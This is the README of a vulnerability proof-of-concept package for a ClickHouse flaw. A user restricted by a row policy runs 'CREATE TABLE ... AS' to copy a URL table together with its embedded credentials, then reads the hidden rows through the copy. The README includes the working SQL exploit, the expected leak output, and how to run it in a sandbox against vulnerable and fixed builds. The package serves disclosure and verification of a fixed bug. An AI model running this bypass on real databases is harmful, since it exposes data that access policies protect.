# vulnz-350 — ClickHouse `CREATE TABLE dst AS src` row-policy bypass

Feed entry: <https://vulnz.watch/v/350> (`multibranch:clickhouse/clickhouse:2026-12-13`)

An authenticated ClickHouse user whose access to a table is limited by a **row
policy** can run

```sql
CREATE TABLE copy AS src;
```

`src` is a table whose engine holds credentials in its definition (a `URL`
table here). `SHOW CREATE TABLE` masks those credentials, but `CREATE TABLE AS`
copies the raw engine definition — credentials included — and the copy is a new
table name, so the row policy of `src` does not apply to `copy`. The user reads
every row of the source through `copy`, including the rows the policy hides.

The fix (ClickHouse PR #140617) refuses such a copy when a restrictive row
policy applies to the user on the source, on the target chain of an `Alias`
source, or on a `TimeSeries` inner table.

| build | tag | behaviour |
|---|---|---|
| vulnerable | `v26.11.18.10-stable` | copy succeeds; restricted user reads the hidden row |
| fixed | `v26.11.19.9-stable` | `ACCESS_DENIED` (code 497), *"because a row policy applies to it"* |

Both are official, checksum-pinned release binaries (`clickhouse-common-static`,
sha256 in the `Dockerfile`), no source build required.

## Run

```sh
./verify.sh          # build the image, run both builds, write result.json
./verify.sh --json   # same and print result.json
```

`verify.sh` builds `vulnz-350-poc:local` from this directory and runs it with
`--network=none --cap-drop=ALL --security-opt=no-new-privileges --memory=3g`.
Inside, `poc.py` starts a `clickhouse-server` of each build in turn with a
minimal embedded configuration, drives one SQL scenario over the HTTP
interface, and prints `OBS key=value` lines plus a JSON block. The script turns
those into `result.json`; it exits non-zero on any failed check.

Fresh build/run logs of a re-run go to a temporary directory outside the
package (`${TMPDIR:-/tmp}/vulnz-350-verify.$$`, override with `VERIFY_LOG_DIR`);
they are removed on success and kept on failure. `expected/build.txt` and
`expected/verify-run.txt` are the frozen evidence of the canonical run and are
never rewritten by `verify.sh`. Re-running therefore leaves the package tree
untouched apart from `result.json`, whose `checked_at` and sha256 change while
`evidence_digest` stays `sha256:e615e169…`; the shipped `result.json` is the
one whose sha256 is frozen in `poc.json.verification.result_sha256`.

A run takes about 15 s once the image is built (the image itself is large: two
270 MB release tarballs unpack to two ~730 MB binaries).

## Scenario (`poc.py`)

1. Serve `1,alpha` / `2,TOPSECRET` from a local HTTP endpoint that requires HTTP
   basic auth `poc_user:poc_password`.
2. As `default`:
   ```sql
   CREATE DATABASE poc;
   CREATE USER poc_user;                      -- no password
   GRANT CREATE TABLE, SHOW COLUMNS, SELECT ON poc.* TO poc_user;
   GRANT URL ON *.* TO poc_user;
   GRANT TABLE ENGINE ON URL TO poc_user;
   CREATE TABLE poc.url_src (id UInt64, secret String)
     ENGINE = URL('http://poc_user:poc_password@127.0.0.1:<port>/data.csv', 'CSV');
   CREATE ROW POLICY pol ON poc.url_src FOR SELECT USING id = 1 TO poc_user;
   ```
3. As `poc_user`:
   ```sql
   SELECT id, secret FROM poc.url_src;        -- 1:alpha only, the policy works
   CREATE TABLE poc.copy_url AS poc.url_src;  -- the copy of the masked definition
   SELECT id, secret FROM poc.copy_url;       -- 1:alpha, 2:TOPSECRET on a vulnerable build
   ```
   The endpoint rejects unauthenticated requests, so a successful read of the
   copy also proves the copy kept the credentials.
4. Control: `DROP ROW POLICY pol`, then the same copy is allowed on **both**
   builds, so the refusal is specific to the row policy.

`result.json` records the normalized observations, the per-check status, the
`evidence_digest` (sha256 over the sorted observations) and `pass`. The digest
is stable across runs, machines and the host/container boundary; the shipped
`result.json` is the canonical run whose sha256 is frozen in
`poc.json.verification.result_sha256`.

## Expected observations

```text
vuln_version=26.11.18.10
vuln_baseline_rows=1:alpha
vuln_copy_created=yes
vuln_copy_rows=1:alpha,2:TOPSECRET
vuln_copy_leaks_hidden_row=yes
vuln_control_copy_after_policy_drop=yes
fixed_version=26.11.19.9
fixed_baseline_rows=1:alpha
fixed_copy_created=no
fixed_copy_status=403
fixed_copy_error_code=497
fixed_copy_error_name=ACCESS_DENIED
fixed_copy_error_row_policy=yes
fixed_control_copy_after_policy_drop=yes
evidence_digest=sha256:e615e169c7d6e06740f1d4c0d095c9c67b6b07cd3079220a24f37ba78f437710
```

## Files

| file | purpose |
|---|---|
| `Dockerfile` | pinned vulnerable/fixed ClickHouse builds, non-root runtime |
| `poc.py` | server harness + SQL scenario + machine observations |
| `verify.sh` | build, run with no network, classify, write `result.json` |
| `fix-create-as-masked-definition.patch` | upstream backport commit for this bug (26.11) |
| `expected/verify-run.txt` | captured run of both builds (frozen, read-only evidence) |
| `expected/build.txt` | captured image build (frozen, read-only evidence) |
| `result.json` | structured observations of the canonical run (sha256 and `checked_at` frozen in `poc.json`) |
| `analysis.md` | root cause, reachability, impact, caveats |
| `.dockerignore` | keeps the evidence out of the image build context |

The package contains exactly these files (plus `poc.json` and `job.json`); no
runtime state, transcripts or review files live here.

## Notes

- `MAINTENANCE_LIKELY` / exploitability: this is an authorisation defect, not a
  memory-safety bug. No sanitizer is involved and no RCE is claimed.
- The package only relies on `127.0.0.1` inside the container; the container is
  started with `--network=none` and writes nothing outside its own filesystem.
- The copy inherits `poc_user:poc_password` from the source definition; only the
  local throw-away endpoint sees it.
